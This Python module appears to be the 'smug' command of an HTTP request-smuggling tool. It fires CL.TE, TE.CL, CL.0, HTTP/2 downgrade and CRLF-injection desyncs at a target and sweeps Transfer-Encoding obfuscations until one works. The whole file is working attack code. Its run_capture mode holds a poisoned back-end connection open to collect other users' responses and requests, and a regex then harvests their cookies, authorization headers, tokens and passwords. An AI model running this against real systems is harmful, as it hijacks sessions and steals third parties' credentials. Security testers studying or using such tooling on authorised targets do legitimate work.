"""The `smug` command: one explicit smuggling attempt, with the raw result shown.

Unlike `test` (which sweeps a matrix of probes and classifies each VULN/SAFE),
`smug` fires a *single* chosen technique and hands back the actual HTTP that
came off the wire — the smuggling request, the carrier response, and the
follow-up ("victim") response that a desync would poison. That raw exchange is
what lets an operator confirm the bug and pivot by hand, and it is what
`--output` writes to disk verbatim.
"""
from __future__ import annotations

import re
import time
from dataclasses import dataclass, field

from . import advanced
from . import fingerprint as fp
from . import h2smuggle
from . import techniques
from .core import CRLF, Connection, Response, Target, find_match, send_once
from .engine import Options
from .mutations import TE_MUTATIONS
from .oracle import (OracleConfig, _run_differential, _send_with_pause, early_read,
                     measure_baseline, supports_sticky)
from .results import Finding
from .techniques import BuildCtx, Probe, _raw, smuggled_request


# --------------------------------------------------------------------------- #
# Catalogue of techniques `smug` can fire (one at a time)
# --------------------------------------------------------------------------- #
@dataclass
class TechniqueInfo:
    name: str
    kind: str   # differential | timing | info | h2
    desc: str


TECHNIQUES: list[TechniqueInfo] = [
    TechniqueInfo("CL.TE", "differential",
                  "front-end Content-Length, back-end Transfer-Encoding"),
    TechniqueInfo("TE.CL", "differential",
                  "front-end Transfer-Encoding, back-end Content-Length"),
    TechniqueInfo("CL.CL", "differential",
                  "duplicate Content-Length parsed differently per hop"),
    TechniqueInfo("CL.0", "differential",
                  "back-end ignores the body (Content-Length treated as 0)"),
    TechniqueInfo("0.CL", "differential",
                  "front-end ignores the body; back-end reads it as a request"),
    TechniqueInfo("BARE-LF", "timing",
                  "bare-LF header line-ending desync"),
    TechniqueInfo("EXPECT", "timing",
                  "Expect: 100-continue flips which hop honours TE"),
    TechniqueInfo("PAUSE", "timing",
                  "pause-based read-timeout desync (headers flushed, body held)"),
    TechniqueInfo("CONN-STATE", "info",
                  "first-request routing / validation bypass on a reused socket"),
    TechniqueInfo("H2.CL", "h2",
                  "HTTP/2 -> HTTP/1 content-length downgrade"),
    TechniqueInfo("H2.TE", "h2",
                  "HTTP/2 -> HTTP/1 injected transfer-encoding downgrade"),
    TechniqueInfo("H2.CRLF", "h2",
                  "HTTP/2 CRLF header injection"),
]
_BY_NAME = {t.name: t for t in TECHNIQUES}


def technique_names() -> list[str]:
    return [t.name for t in TECHNIQUES]


# --------------------------------------------------------------------------- #
# Result types
# --------------------------------------------------------------------------- #
@dataclass
class Exchange:
    """One request sent and the response it drew (if any)."""
    label: str
    request: bytes
    response: Response | None = None
    h2: "h2smuggle.H2Result | None" = None
    error: str | None = None
    leaks: list[str] = field(default_factory=list)  # secrets/request-lines captured


@dataclass
class SmugResult:
    target: Target
    technique: str
    kind: str
    server: fp.ServerInfo
    finding: Finding
    exchanges: list[Exchange] = field(default_factory=list)
    canary: str = ""
    attempts: int = 1
    extra: list[Finding] = field(default_factory=list)  # every other confirmed desync

    @property
    def findings(self) -> list[Finding]:   # so exit_code() can treat it uniformly
        return [self.finding] + self.extra


# --------------------------------------------------------------------------- #
# Probe selection
# --------------------------------------------------------------------------- #
def _te_plain():
    return next(m for m in TE_MUTATIONS if m.key == "te.plain")


def build_single_probe(ctx: BuildCtx, technique: str) -> Probe | None:
    """Return the single most useful probe for a chosen H1/advanced technique.

    H2 techniques return None (they are driven through the h2 state machine, not
    a raw socket) and are handled separately in run_smug.
    """
    t = technique.upper()
    te = _te_plain()
    # smug delivers the user's *actual* request (not the canary detection probe).
    sm = smuggled_request(ctx)
    if t == "CL.TE":
        return techniques.clte_differential(ctx, te, level=3, smuggled=sm)
    if t == "TE.CL":
        return techniques.tecl_differential(ctx, te, level=3, smuggled=sm)
    if t == "CL.CL":
        return techniques.clcl_differential(ctx, level=3, smuggled=sm)
    if t == "CL.0":
        return techniques.cl0_differential(ctx, level=3, smuggled=sm)
    if t == "0.CL":
        return techniques.zerocl_differential(ctx, level=3, smuggled=sm)
    if t == "BARE-LF":
        return advanced.bare_lf(ctx, level=3)
    if t == "EXPECT":
        return advanced.expect_100(ctx, level=3)
    if t == "PAUSE":
        return advanced.pause_based(ctx, level=3)
    if t == "CONN-STATE":
        return advanced.connection_state(ctx, level=3)
    return None


# --------------------------------------------------------------------------- #
# Execution
# --------------------------------------------------------------------------- #
def _ctx(target: Target, opts: Options) -> BuildCtx:
    smug_path = opts.smuggle if opts.smuggle.startswith("/") else "/" + opts.smuggle
    smug_host = ""
    if "://" in opts.smuggle:
        u = Target.parse(opts.smuggle)
        smug_path = u.path
        smug_host = u.host_header  # e.g. -x http://localhost/admin -> "localhost"
    return BuildCtx(
        target=target, outer_method=opts.outer_method,
        outer_headers=opts.outer_headers, smuggle_method=opts.smuggle_method,
        smuggle_path=smug_path, smuggle_headers=opts.smuggle_headers,
        smuggle_body=opts.smuggle_body, smuggle_host=smug_host,
        inject_headers=opts.inject_headers, inject_content=opts.inject_content,
        canary=opts.canary,
    )


def _measure_baselines(target, ctx, cfg):
    """Two clean victim responses + whether they agree (deterministic endpoint)."""
    victim = _raw("GET", ctx.path, ctx.host, [], b"")
    try:
        clean = send_once(target, victim, timeout=cfg.timeout, verify=cfg.verify)
        clean2 = send_once(target, victim, timeout=cfg.timeout, verify=cfg.verify)
    except Exception:  # noqa: BLE001
        return None, None, False
    stable = (clean.status == clean2.status and clean.body == clean2.body)
    return clean, clean2, stable


def _drain_all(c, cfg, cap: int = 6):
    """Read every response currently queued on the socket (the smuggled
    request's response often arrives *after* the carrier/benign one)."""
    blob = b""
    first = None
    for _ in range(cap):
        try:
            r = c.read_response(timeout=min(1.5, cfg.hang_timeout))
        except Exception:  # noqa: BLE001
            break
        if r.status is None and not r.raw:
            break
        if first is None:
            first = r
        blob += r.raw
        if r.closed:
            break
    return first, blob


def _blob_response(first, blob) -> Response:
    """Wrap the drained bytes as a single Response for display/scan/compare."""
    if first is None:
        return Response(status=None, reason="", headers=[], body=blob, raw=blob,
                        elapsed=0.0, timed_out=False, closed=False)
    return Response(status=first.status, reason=first.reason, headers=first.headers,
                    body=blob, raw=blob, elapsed=first.elapsed,
                    timed_out=first.timed_out, closed=first.closed)


# Success-regex matching is shared with the oracle (identical criterion everywhere).
_find_match = find_match


def _exec_differential(target, ctx, probe, cfg, canary, baselines=None, match=None):
    """Confirm + capture a desync for `smug`. The VERDICT is produced by the
    oracle's single canonical routine (`oracle._run_differential`) - IDENTICAL to
    what `test` reports - so the two can never disagree. Here we additionally pass
    `match` (the success regex) and a `capture` sink, then turn the captured
    (label, request, response) tuples into Exchanges so smug can print the raw
    smuggled response. `baselines` is ignored (the oracle caches its own)."""
    cap: list = []
    finding = _run_differential(target, ctx, probe, cfg, match=match, capture=cap)
    exchanges = [Exchange(lbl, req, resp) for lbl, req, resp in cap]
    return finding, exchanges


def _exec_timing(target, ctx, probe, cfg, baseline):
    try:
        with Connection(target, timeout=cfg.hang_timeout, verify=cfg.verify) as c:
            _send_with_pause(c, probe.primary, probe.pause_after, probe.pause_secs)
            r = c.read_response(timeout=cfg.hang_timeout)
    except Exception as e:  # noqa: BLE001
        return (Finding(f"{probe.cls} smuggle", probe.cls, "error", "n/a",
                        detail=f"transport error: {e}", probe=probe.name),
                [Exchange("smuggle", probe.primary, None, error=str(e))])
    ex = [Exchange("smuggle", probe.primary, r)]
    stalled = r.timed_out or r.elapsed >= baseline + cfg.gap
    if stalled:
        f = Finding(f"{probe.cls} smuggle", probe.cls, "vuln", "likely",
                    detail=f"request stalled ({r.elapsed:.2f}s vs baseline "
                           f"{baseline:.2f}s) - {probe.description}",
                    evidence={"elapsed": round(r.elapsed, 3),
                              "baseline": round(baseline, 3),
                              "timed_out": r.timed_out},
                    probe=probe.name, mutation_key=probe.mutation_key)
    else:
        f = Finding(f"{probe.cls} smuggle", probe.cls, "safe", "n/a",
                    detail=f"no stall ({r.elapsed:.2f}s vs baseline {baseline:.2f}s)",
                    evidence={"elapsed": round(r.elapsed, 3),
                              "baseline": round(baseline, 3)},
                    probe=probe.name, mutation_key=probe.mutation_key)
    return f, ex


def _exec_info(target, ctx, probe, cfg):
    exs: list[Exchange] = []
    try:
        with Connection(target, timeout=cfg.hang_timeout, verify=cfg.verify) as c:
            c.send(probe.primary)
            r1 = c.read_response(timeout=cfg.timeout)
            exs.append(Exchange("request-1", probe.primary, r1))
            if probe.victim is not None:
                c.send(probe.victim)
                r2 = c.read_response(timeout=cfg.timeout)
                exs.append(Exchange("request-2 (on reused socket)", probe.victim, r2))
    except Exception as e:  # noqa: BLE001
        return (Finding(f"{probe.cls}", probe.cls, "error", "n/a",
                        detail=f"transport error: {e}", probe=probe.name), exs)
    f = Finding(f"{probe.cls}", probe.cls, "info", "n/a",
                detail=probe.description + " - compare the two responses below",
                probe=probe.name, needs_sticky=probe.needs_sticky)
    return f, exs


def _exec_h2(target, ctx, technique, cfg, canary, match=None):
    scheme = "https" if target.tls else "http"
    auth = target.host_header

    def pseudo(method, path=ctx.path):
        return [(":method", method), (":authority", auth),
                (":scheme", scheme), (":path", path)]

    if not h2smuggle.h2_available():
        return (Finding(f"{technique} smuggle", technique, "info", "n/a",
                        detail="h2 library unavailable - pip install h2"), [])

    base = h2smuggle.send_h2(target, pseudo("GET"),
                             timeout=cfg.hang_timeout, verify=cfg.verify)
    if base.status is None and base.error:
        return (Finding(f"{technique} smuggle", technique, "info", "n/a",
                        detail=f"target did not complete an h2 request: {base.error}",
                        evidence=base.summary()), [])

    # The real smuggled request to deliver over the downgrade.
    smug_line = f"{ctx.smuggle_method} {ctx.smuggle_path} HTTP/1.1\r\n".encode()
    smug_req = smug_line + f"Host: {ctx.shost}\r\n".encode() + b"\r\n"
    follow = pseudo("GET")

    if technique == "H2.CL":
        headers = pseudo("POST") + [("content-length", "0")]
        body = smug_req
        label = f"H2.CL downgrade (content-length 0 + {len(body)}B smuggled)"
    elif technique == "H2.TE":
        headers = pseudo("POST") + [("transfer-encoding", "chunked")]
        body = b"0\r\n\r\n" + smug_req
        label = "H2.TE downgrade (injected transfer-encoding)"
    else:  # H2.CRLF -> request splitting (Host-first so it survives rewriting)
        inj = (f"x\r\nHost: {ctx.shost}\r\n\r\n{ctx.smuggle_method} "
               f"{ctx.smuggle_path} HTTP/1.1\r\nFoo: bar")
        headers = pseudo("GET") + [("foo", inj)]
        body = b""
        label = "H2.CRLF request splitting (CRLF in header value)"

    crafted, foll = h2smuggle.send_h2_pair(
        target, headers, body, follow, timeout=cfg.hang_timeout, verify=cfg.verify)
    req_repr = ("\n".join(f"{n}: {v}" for n, v in headers)).encode()
    if body:
        req_repr += b"\n\n" + body
    ex = [Exchange(label, req_repr, h2=crafted),
          Exchange(f"follow-up (smuggled {ctx.smuggle_path} if downgraded)",
                   b"GET " + ctx.path.encode() + b" HTTP/2", h2=foll)]

    matched = _find_match(foll.body, match) or _find_match(crafted.body, match)
    delivered = (foll.status is not None and base.status is not None
                 and (foll.status != base.status
                      or (foll.body and foll.body != base.body)))
    if matched:
        f = Finding(f"{technique} smuggle", technique, "vuln", "confirmed",
                    detail=f"HTTP/2 downgrade delivered the smuggled request - "
                           f"--match hit: {matched}",
                    evidence={"match": matched, "follow": foll.summary()},
                    exploited=True)
    elif delivered:
        f = Finding(f"{technique} smuggle", technique, "vuln", "likely",
                    detail=f"follow-up over the same h2 connection changed "
                           f"({base.status}->{foll.status}, "
                           f"{len(base.body)}->{len(foll.body)}B) - the downgrade "
                           f"delivered the smuggled {ctx.smuggle_path}",
                    evidence={"baseline": base.summary(), "follow": foll.summary()})
    elif crafted.timed_out or foll.timed_out:
        f = Finding(f"{technique} smuggle", technique, "suspicious", "possible",
                    detail="h2 request/follow stalled (possible downgrade desync - "
                           "verify)", evidence={"crafted": crafted.summary(),
                                                "follow": foll.summary()})
    else:
        f = Finding(f"{technique} smuggle", technique, "safe", "n/a",
                    detail=f"no downgrade delivery (crafted status {crafted.status}, "
                           f"reset={crafted.reset}); front-end validated the "
                           f"downgrade or end-to-end h2",
                    evidence={"crafted": crafted.summary(), "follow": foll.summary()})
    return f, ex


# --------------------------------------------------------------------------- #
# Mutation sweep (so `smug` finds the obfuscation that actually desyncs, the
# same way `test --level 2` does, instead of only trying plain chunked)
# --------------------------------------------------------------------------- #
def _mut_label(key: str) -> str:
    for m in TE_MUTATIONS:
        if m.key == key:
            return m.label
    return key or "?"


def _select_mutations(opts: Options):
    if opts.te_mutation:
        q = opts.te_mutation.lower()
        sel = [m for m in TE_MUTATIONS
               if m.key.lower() == q or q in m.label.lower() or q in m.key.lower()]
        return sel or [_te_plain()]
    return list(TE_MUTATIONS)  # full sweep


def _exec_differential_sweep(target, ctx, technique, opts, cfg, progress=None):
    """Try the technique across TE obfuscations; return the first that delivers a
    distinct smuggled response (or the most interesting non-vuln result)."""
    sm = smuggled_request(ctx)
    t = technique.upper()
    if t in ("CL.CL", "CL.0", "0.CL"):
        return _exec_differential(target, ctx, build_single_probe(ctx, technique),
                                  cfg, opts.canary)

    muts = _select_mutations(opts)
    baselines = _measure_baselines(target, ctx, cfg)
    # Lighter retries while sweeping many mutations; the winner is re-shown as-is.
    sweep_cfg = (cfg if len(muts) <= 1 else
                 OracleConfig(timeout=cfg.timeout, hang_timeout=cfg.hang_timeout,
                              gap=cfg.gap, retries=min(cfg.retries, 1),
                              verify=cfg.verify))
    builder = techniques.tecl_differential if t == "TE.CL" else techniques.clte_differential
    # G11: optionally layer line-ending transforms (bare LF / CR) on each probe.
    from dataclasses import replace as _replace
    from .mutations import le_bare_cr, le_bare_lf
    le_variants = [("", lambda b: b)]
    if getattr(opts, "deep", False):
        le_variants += [(" +bare-LF", le_bare_lf), (" +bare-CR", le_bare_cr)]
    best = None           # best non-vuln fallback
    winners = []          # (finding, ex, te) confirmed desyncs
    done = False
    for i, te in enumerate(muts, 1):
        if done:
            break
        base_probe = builder(ctx, te, level=3, smuggled=sm)
        for le_label, le_fn in le_variants:
            if progress and (len(muts) > 1 or le_label):
                progress(f"[{i}/{len(muts)}] {t} via {te.label}{le_label}")
            probe = (base_probe if not le_label
                     else _replace(base_probe, primary=le_fn(base_probe.primary)))
            finding, ex = _exec_differential(target, ctx, probe, sweep_cfg,
                                             opts.canary, baselines=baselines,
                                             match=opts.match)
            if finding.severity == "vuln":
                finding.mutation_key = te.key
                finding.title = f"{t} smuggle [{te.label}{le_label}]"
                winners.append((finding, ex, te))
                # Default: keep testing every obfuscation/direction. Only stop
                # early on a --match hit when --stop-on-success is set.
                if finding.evidence.get("match") and getattr(
                        opts, "stop_on_success", False):
                    done = True
                    break
            elif best is None or finding.rank > best[0].rank:
                best = (finding, ex)

    if winners:
        # Rank: a --match hit wins; otherwise the obfuscation that delivered the
        # most real content (e.g. a 4 KB admin page beats a 61-byte 401).
        def score(w):
            f = w[0]
            return (1 if f.evidence.get("match") else 0,
                    f.evidence.get("captured_len", 0))
        winners.sort(key=score, reverse=True)
        finding, ex, te = winners[0]
        finding.detail += f"  [working TE obfuscation: {te.label!r} ({te.key})]"
        if len(winners) > 1:
            finding.evidence["also_desynced"] = [w[2].key for w in winners[1:]]
        return finding, ex, [w[0] for w in winners[1:]]

    finding, ex = best if best else (
        Finding(f"{t} smuggle", t, "safe", "n/a", detail="no response"), [])
    if len(muts) > 1 and finding.severity != "vuln":
        finding.detail += (f"  [swept {len(muts)} TE obfuscations; none delivered a "
                           f"distinct smuggled response]")
    return finding, ex, []


# --------------------------------------------------------------------------- #
# Listen / request-capture mode
# --------------------------------------------------------------------------- #
# Markers worth surfacing if they appear in a captured response but not in the
# clean baseline (i.e. they leaked from another user's traffic).
# Generic credential markers only - NO flag/CTF tokens are hardcoded; pass
# --match to hunt for a specific token (e.g. a flag format).
_SECRET_RE = re.compile(
    rb"(?i)(set-cookie:[^\r\n]*|cookie:[^\r\n]*|authorization:[^\r\n]*|"
    rb"x-api-key:[^\r\n]*|csrf[^\r\n]{0,48}|session[=:][^\r\n]{0,64}|"
    rb"token[=:][^\r\n]{0,64}|secret[^\r\n]{0,48}|password[^\r\n]{0,48})")

_REQLINE_RE = re.compile(
    rb"(?i)(GET|POST|PUT|HEAD|OPTIONS|DELETE|PATCH) [^\r\n]{1,160} HTTP/1\.[01]")


def _scan_secrets(raw: bytes, baseline: bytes) -> list[str]:
    out: list[str] = []
    for m in _SECRET_RE.finditer(raw):
        s = m.group()
        if s not in baseline:
            txt = s.decode("latin-1", "replace").strip()
            if txt not in out:
                out.append(txt)
    return out


def _foreign_reqlines(raw: bytes, baseline: bytes) -> list[str]:
    out: list[str] = []
    for m in _REQLINE_RE.finditer(raw):
        s = m.group()
        if s not in baseline:
            txt = s.decode("latin-1", "replace")
            if txt not in out:
                out.append(txt)
    return out


def _interesting(resp: Response | None, baseline: Response | None) -> bool:
    if resp is None:
        return False
    base_raw = b"" if baseline is None else baseline.raw
    if resp.body and baseline is not None and resp.body != baseline.body:
        return True
    if _scan_secrets(resp.raw, base_raw):
        return True
    if _foreign_reqlines(resp.raw, base_raw):
        return True
    return False


def _oversized_smuggled(ctx: BuildCtx, n: int, seed: bytes = b"q=") -> bytes:
    """A smuggled request whose Content-Length (n) is larger than the body we
    actually send (seed), so the back-end keeps reading and the *victim's* next
    request is appended into this request's body (classic request-capture)."""
    def have(key: str) -> bool:
        return any(name.lower() == key for name, _ in ctx.smuggle_headers)

    lines = [f"{ctx.smuggle_method} {ctx.smuggle_path} HTTP/1.1".encode()]
    if not have("host"):
        lines.append(f"Host: {ctx.shost}".encode())
    for name, v in ctx.smuggle_headers:
        lines.append(f"{name}: {v}".encode())
    if not have("content-type"):
        lines.append(b"Content-Type: application/x-www-form-urlencoded")
    lines.append(f"Content-Length: {n}".encode())
    lines.append(b"")
    return CRLF.join(lines) + CRLF + seed


def _build_capture_primary(ctx: BuildCtx, technique: str, capture_length: int) -> Probe:
    sm = (_oversized_smuggled(ctx, capture_length) if capture_length > 0
          else smuggled_request(ctx))
    te = _te_plain()
    if technique.upper() == "TE.CL":
        return techniques.tecl_differential(ctx, te, level=3, smuggled=sm)
    return techniques.clte_differential(ctx, te, level=3, smuggled=sm)  # CL.TE default


def run_capture(opts: Options, ctx: BuildCtx, target: Target, cfg: OracleConfig,
                server, on_capture=None, progress=None) -> SmugResult:
    """Keep a desync armed over a window and collect what other users leak.

    Two strategies, both over --listen-time seconds:
      * capture_length == 0 (default): response-queue poisoning - smuggle a
        complete extra request to offset the back-end's response queue, then poll
        with benign requests; a victim's response can surface in our reads.
      * capture_length > 0: request-capture - smuggle a request whose
        Content-Length is larger than its body, so the victim's request bytes are
        appended into it (shows up if the endpoint reflects/stores the body).
    """
    technique = (opts.technique or "CL.TE").upper()
    probe = _build_capture_primary(ctx, technique, opts.capture_length)
    poll_send = opts.capture_length == 0
    rb = getattr(opts, "read_back", None)
    if rb:  # G5: poll the storage/display page to read captured victim data
        rb_path = rb if rb.startswith("/") else "/" + rb
        benign = _raw("GET", rb_path, ctx.host, [], b"")
        poll_send = True
    else:
        benign = _raw("GET", ctx.path, ctx.host, [], b"")
    try:
        baseline = send_once(target, benign, timeout=cfg.timeout, verify=cfg.verify)
    except Exception:  # noqa: BLE001
        baseline = None

    deadline = time.monotonic() + max(1.0, opts.listen_time)
    captures: list[Exchange] = []
    seen: set[bytes] = set()
    rounds = 0
    read_to = min(5.0, cfg.hang_timeout)

    base_raw = b"" if baseline is None else baseline.raw

    def record(label: str, req: bytes, resp: Response) -> None:
        m = _find_match(resp.raw, opts.match)
        if resp.raw in seen or not (_interesting(resp, baseline) or m):
            return
        seen.add(resp.raw)
        leaks = _scan_secrets(resp.raw, base_raw) + _foreign_reqlines(resp.raw, base_raw)
        if m:
            leaks = [m] + leaks
        ex = Exchange(label, req, resp, leaks=list(dict.fromkeys(leaks)))
        captures.append(ex)
        if on_capture is not None:
            try:
                on_capture(ex, baseline)
            except Exception:  # noqa: BLE001
                pass

    while time.monotonic() < deadline:
        rounds += 1
        if progress and rounds % 5 == 1:
            progress(f"listening (round {rounds}, "
                     f"{max(0, deadline - time.monotonic()):.0f}s left, "
                     f"{len(captures)} capture(s))")
        try:
            with Connection(target, timeout=cfg.hang_timeout, verify=cfg.verify) as c:
                c.send(probe.primary)
                carrier = c.read_response(timeout=min(3.0, cfg.hang_timeout))
                record(f"carrier r{rounds}", probe.primary, carrier)
                while time.monotonic() < deadline:
                    if poll_send:
                        try:
                            c.send(benign)
                        except Exception:  # noqa: BLE001
                            break
                        time.sleep(0.15)
                    resp = c.read_response(timeout=read_to)
                    if resp.closed and resp.status is None and not resp.raw:
                        break
                    if resp.timed_out and resp.status is None and not resp.raw:
                        continue  # nothing yet; keep the poison armed
                    record(f"r{rounds}", benign if poll_send else probe.primary, resp)
                    if resp.closed:
                        break
        except Exception:  # noqa: BLE001
            pass
        time.sleep(0.1)

    leaks: list[str] = []
    for ex in captures:
        if ex.response is not None:
            base_raw = b"" if baseline is None else baseline.raw
            leaks += _scan_secrets(ex.response.raw, base_raw)
            leaks += _foreign_reqlines(ex.response.raw, base_raw)
    leaks = list(dict.fromkeys(leaks))

    if captures:
        detail = (f"captured {len(captures)} anomalous response(s) over {rounds} "
                  f"round(s) in ~{opts.listen_time:.0f}s")
        if leaks:
            detail += "; leaked: " + ", ".join(leaks[:8])
        finding = Finding(f"{technique} capture", technique, "vuln", "confirmed",
                          detail=detail,
                          evidence={"rounds": rounds, "captures": len(captures),
                                    "leaks": leaks}, needs_sticky=True, exploited=True)
    else:
        finding = Finding(
            f"{technique} capture", technique, "info", "n/a",
            detail=f"no foreign traffic captured in {rounds} round(s) over "
                   f"~{opts.listen_time:.0f}s (no active victim, no shared back-end "
                   f"connection, or the endpoint does not reflect) - try a longer "
                   f"--listen-time, --capture-length, or a different -x endpoint",
            evidence={"rounds": rounds}, needs_sticky=True)

    return SmugResult(target=target, technique=technique, kind="capture",
                      server=server, finding=finding, exchanges=captures,
                      canary=opts.canary, attempts=rounds)


# --------------------------------------------------------------------------- #
# Entry point
# --------------------------------------------------------------------------- #
def _auto_sweep(target, ctx, opts, cfg, progress=None):
    """Sweep both desync directions x TE obfuscations. Returns
    (primary_finding, primary_exchanges, chosen_direction, all_other_findings).
    Tests every obfuscation/direction by default (see --stop-on-success)."""
    results = []
    extra = []
    for tt in ("TE.CL", "CL.TE"):
        if progress:
            progress(f"AUTO: sweeping {tt}")
        f, ex, more = _exec_differential_sweep(target, ctx, tt, opts, cfg, progress)
        f.cls = tt
        results.append((f, ex, tt))
        extra += more
        if f.evidence.get("match") and getattr(opts, "stop_on_success", False):
            break
    results.sort(key=lambda r: (1 if r[0].severity == "vuln" else 0,
                                1 if r[0].evidence.get("match") else 0,
                                r[0].evidence.get("captured_len", 0), r[0].rank),
                 reverse=True)
    primary_f, primary_ex, chosen = results[0]
    # every confirmed finding except the primary (the non-chosen direction's
    # primary + all its secondary winners)
    others = extra + [r[0] for r in results[1:] if r[0].severity == "vuln"]
    return primary_f, primary_ex, chosen, others


def _h2_cve_extras(target, ctx, cfg, server, opts, h1_findings,
                   progress=None, on_finding=None):
    """Also detect + exploit HTTP/2 downgrade smuggling and known CVEs during a
    smug AUTO run, so those vectors are not silently missed. Returns
    (extra_findings, extra_exchanges) to merge into the result; only confirmed /
    suspicious findings are kept (SAFE/INFO noise dropped). Raw H2 exchanges are
    captured for a confirmed H2 technique so the result is shown, not just named."""
    extra_f, extra_ex = [], []

    def _emit(f):
        extra_f.append(f)
        if on_finding is not None:
            try:
                on_finding(f)
            except Exception:  # noqa: BLE001
                pass

    # --- HTTP/2 downgrade smuggling ---
    if not opts.no_h2 and h2smuggle.h2_available():
        if progress:
            progress("smug: probing HTTP/2 downgrade smuggling")
        smug_path = ctx.smuggle_path if ctx.smuggle_path not in (None, "/") else "/admin"
        try:
            h2f = h2smuggle.run_h2_probes(target, target.path, cfg, level=2,
                                          smuggle_path=smug_path, match=opts.match,
                                          canary=opts.canary)
        except Exception:  # noqa: BLE001
            h2f = []
        for f in h2f:
            if f.severity in ("vuln", "suspicious"):
                _emit(f)
        h2_vuln = next((f for f in h2f if f.severity == "vuln"
                        and f.cls in ("H2.CL", "H2.TE", "H2.CRLF")), None)
        if h2_vuln is not None:   # re-run that technique to capture the raw exchange
            try:
                _ef, _ex = _exec_h2(target, ctx, h2_vuln.cls, cfg, opts.canary,
                                    match=opts.match)
                extra_ex += _ex
            except Exception:  # noqa: BLE001
                pass

    # --- CVE attribution (on confirmed mutations) + active CVE probes ---
    if opts.cve:
        if progress:
            progress("smug: CVE attribution + probes")
        try:
            baseline = measure_baseline(target, ctx, cfg)
        except Exception:  # noqa: BLE001
            baseline = 0.0
        try:
            for f in fp.attribute_mutations(h1_findings, server):
                _emit(f)
            for f in fp.run_probe_plugins(target, ctx, cfg, baseline, server,
                                          3, h2smuggle.h2_available()):
                if f.severity in ("vuln", "suspicious"):
                    _emit(f)
        except Exception:  # noqa: BLE001
            pass
    return extra_f, extra_ex


def run_smug(opts: Options, progress=None, on_finding=None,
             on_capture=None) -> SmugResult:
    technique = (opts.technique or "AUTO").upper()
    if technique == "TE.TE":
        technique = "AUTO"  # TE.TE == the obfuscation sweep over both directions
    target = Target.parse(opts.target)
    ctx = _ctx(target, opts)
    cfg = OracleConfig(timeout=opts.timeout, hang_timeout=opts.hang_timeout,
                       gap=opts.gap, retries=opts.retries, verify=opts.verify)
    server = fp.identify_server(target, cfg)

    if opts.listen:
        return run_capture(opts, ctx, target, cfg, server,
                           on_capture=on_capture, progress=progress)

    if technique == "AUTO":
        finding, exchanges, chosen, extra = _auto_sweep(target, ctx, opts, cfg,
                                                        progress)
        # AUTO is the comprehensive mode: also detect+exploit H2 downgrade
        # smuggling and CVEs, and surface their results too.
        ef, eex = _h2_cve_extras(target, ctx, cfg, server, opts,
                                 [finding] + extra, progress, on_finding)
        extra = extra + ef
        exchanges = exchanges + eex
        if on_finding is not None:
            try:
                on_finding(finding)
            except Exception:  # noqa: BLE001
                pass
        return SmugResult(target=target, technique=chosen, kind="differential",
                          server=server, finding=finding, exchanges=exchanges,
                          canary=opts.canary, attempts=1 + max(0, opts.retries),
                          extra=extra)

    info = _BY_NAME.get(technique)
    if info is None:
        f = Finding(technique, technique, "error", "n/a",
                    detail=f"unknown technique {technique!r}; "
                           f"choose one of: {', '.join(technique_names())}")
        return SmugResult(target=target, technique=technique, kind="?",
                          server=server, finding=f, canary=opts.canary)

    if progress:
        progress(f"firing {technique} ({info.kind})")

    extra = []
    if info.kind == "h2":
        finding, exchanges = _exec_h2(target, ctx, technique, cfg, opts.canary,
                                      match=opts.match)
    elif info.kind == "differential":
        finding, exchanges, extra = _exec_differential_sweep(target, ctx, technique,
                                                             opts, cfg, progress)
    else:
        probe = build_single_probe(ctx, technique)
        if info.kind == "timing":
            baseline = measure_baseline(target, ctx, cfg)
            finding, exchanges = _exec_timing(target, ctx, probe, cfg, baseline)
        else:
            finding, exchanges = _exec_info(target, ctx, probe, cfg)

    if on_finding is not None:
        try:
            on_finding(finding)
        except Exception:  # noqa: BLE001
            pass

    return SmugResult(target=target, technique=technique, kind=info.kind,
                      server=server, finding=finding, exchanges=exchanges,
                      canary=opts.canary, attempts=1 + max(0, opts.retries),
                      extra=extra)
